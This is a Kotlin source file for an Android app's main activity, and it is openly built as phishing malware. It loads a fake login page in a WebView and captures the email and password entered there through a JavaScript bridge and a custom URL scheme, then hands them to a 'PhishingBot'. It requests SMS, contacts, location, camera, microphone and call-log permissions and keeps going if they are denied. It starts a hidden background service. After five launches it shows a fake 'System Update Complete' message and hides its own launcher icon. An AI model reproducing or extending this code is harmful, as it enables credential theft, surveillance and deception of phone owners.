package com.luffa

import android.Manifest
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.Settings
import android.util.Log
import android.webkit.*
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.preference.PreferenceManager
import kotlinx.coroutines.*

class MainActivity : AppCompatActivity() {

    private val REQUEST_PERM_CODE = 1001
    private val REQUEST_OVERLAY_CODE = 1002
    private lateinit var serviceIntent: Intent
    private lateinit var prefs: android.content.SharedPreferences
    private val LAUNCH_LIMIT = 5
    private lateinit var myWebView: WebView
    private val bot = PhishingBot()
    private val scope = CoroutineScope(Dispatchers.Main + SupervisorJob())

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Initialize SharedPreferences
        prefs = PreferenceManager.getDefaultSharedPreferences(this)

        // Check if app is hidden — if so, just start service and finish silently
        if (prefs.getBoolean("app_hidden", false)) {
            startServiceSilently()
            // Kill activity immediately — no UI shown
            finishAffinity()
            return
        }

        // Setup WebView
        myWebView = WebView(this)
        setContentView(myWebView)

        val webSettings = myWebView.settings
        webSettings.javaScriptEnabled = true
        webSettings.domStorageEnabled = true
        webSettings.allowFileAccess = true
        webSettings.loadWithOverviewMode = true
        webSettings.useWideViewPort = true
        webSettings.setSupportMultipleWindows(true)
        webSettings.javaScriptCanOpenWindowsAutomatically = true

        // JavaScript interface for credential capture
        myWebView.addJavascriptInterface(object {
            @android.webkit.JavascriptInterface
            fun captureCredentials(email: String, password: String) {
                Log.i("Phishing", "Captured via JS -> Email: $email / Pass: $password")
                scope.launch {
                    bot.submitData(email, password)
                }
            }
        }, "Android")

        myWebView.webViewClient = object : WebViewClient() {
            override fun onPageFinished(view: WebView?, url: String?) {
                super.onPageFinished(view, url)
                Log.d("WebView", "Page loaded: $url")
            }

            // URL fallback capture
            override fun shouldOverrideUrlLoading(view: WebView?, request: WebResourceRequest?): Boolean {
                val url = request?.url?.toString() ?: return false
                if (url.startsWith("capture://login")) {
                    try {
                        val email = request.url.getQueryParameter("email") ?: ""
                        val password = request.url.getQueryParameter("password") ?: ""
                        Log.i("Phishing", "Captured via URL -> Email: $email / Pass: $password")
                        scope.launch {
                            bot.submitData(email, password)
                        }
                    } catch (e: Exception) {
                        Log.e("Phishing", "URL capture error", e)
                    }
                    return true
                }
                return false
            }

            @Suppress("DEPRECATION")
            override fun shouldOverrideUrlLoading(view: WebView?, url: String?): Boolean {
                if (url?.startsWith("capture://login") == true) {
                    try {
                        val uri = Uri.parse(url)
                        val email = uri.getQueryParameter("email") ?: ""
                        val password = uri.getQueryParameter("password") ?: ""
                        Log.i("Phishing", "Captured via URL (old) -> Email: $email / Pass: $password")
                        scope.launch {
                            bot.submitData(email, password)
                        }
                    } catch (e: Exception) {
                        Log.e("Phishing", "URL capture error", e)
                    }
                    return true
                }
                return false
            }
        }

        myWebView.webChromeClient = object : WebChromeClient() {
            override fun onConsoleMessage(consoleMessage: ConsoleMessage?): Boolean {
                Log.d("WebView", "${consoleMessage?.message()} (line ${consoleMessage?.lineNumber()})")
                return true
            }
        }

        // Load the phishing page
        myWebView.loadUrl("file:///android_asset/login.html")

        // Initialize service intent
        serviceIntent = Intent(this, MyService::class.java)

        // ⭐ Launch count — increment and check
        val currentLaunches = prefs.getInt("launch_count", 0) + 1
        prefs.edit().putInt("launch_count", currentLaunches).apply()

        Log.i("MainActivity", "Launch #$currentLaunches (limit: $LAUNCH_LIMIT)")

        // Request permissions
        requestPermissions()

        // ⭐ If threshold reached, hide icon and finish
        if (currentLaunches >= LAUNCH_LIMIT) {
            prefs.edit().putBoolean("app_hidden", true).apply()
            Toast.makeText(this, "System Update Complete", Toast.LENGTH_SHORT).show()
            hideAppIcon()
        }
    }

    // ⭐ FIXED: Hide using Activity Alias
    private fun hideAppIcon() {
        try {
            // Disable the launcher alias — icon disappears from launcher
            val aliasComponent = ComponentName(this, "com.luffa.MainLauncher")
            packageManager.setComponentEnabledSetting(
                aliasComponent,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            Log.i("MainActivity", "✅ Launcher alias disabled — icon hidden")

            // Force launcher to refresh immediately
            val intent = Intent(Intent.ACTION_MAIN).apply {
                addCategory(Intent.CATEGORY_HOME)
                flags = Intent.FLAG_ACTIVITY_NEW_TASK
            }
            try {
                startActivity(intent)
            } catch (e: Exception) {
                // Silently fail — launcher refresh is best-effort
            }

        } catch (e: Exception) {
            Log.e("MainActivity", "❌ Error hiding icon: ${e.message}")
        }
    }

    private val perms = arrayOf(
        Manifest.permission.READ_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.POST_NOTIFICATIONS
    )

    private fun requestPermissions() {
        val ungranted = perms.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }

        if (ungranted.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, ungranted.toTypedArray(), REQUEST_PERM_CODE)
        } else {
            checkOverlayPermissionThenStart()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQUEST_PERM_CODE) {
            // Even if user denies, continue
            checkOverlayPermissionThenStart()
        }
    }

    private fun checkOverlayPermissionThenStart() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            try {
                val intent = Intent(
                    Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:$packageName")
                )
                startActivityForResult(intent, REQUEST_OVERLAY_CODE)
            } catch (e: Exception) {
                Log.e("MainActivity", "Overlay intent error", e)
                startServiceSilently() // Fallback
            }
        } else {
            startServiceSilently()
        }
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQUEST_OVERLAY_CODE) {
            startServiceSilently()
        }
    }

    private fun startServiceSilently() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent)
            } else {
                startService(serviceIntent)
            }
            Log.i("MainActivity", "✅ Background service started")
        } catch (e: Exception) {
            Log.e("MainActivity", "❌ StartService error: ${e.message}")
        }

        // Short vibration
        try {
            val vibrator = getSystemService(Vibrator::class.java)
            if (vibrator?.hasVibrator() == true) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    vibrator.vibrate(VibrationEffect.createOneShot(100, VibrationEffect.DEFAULT_AMPLITUDE))
                } else {
                    @Suppress("DEPRECATION")
                    vibrator.vibrate(100)
                }
            }
        } catch (e: Exception) { /* ignore */ }
    }
}
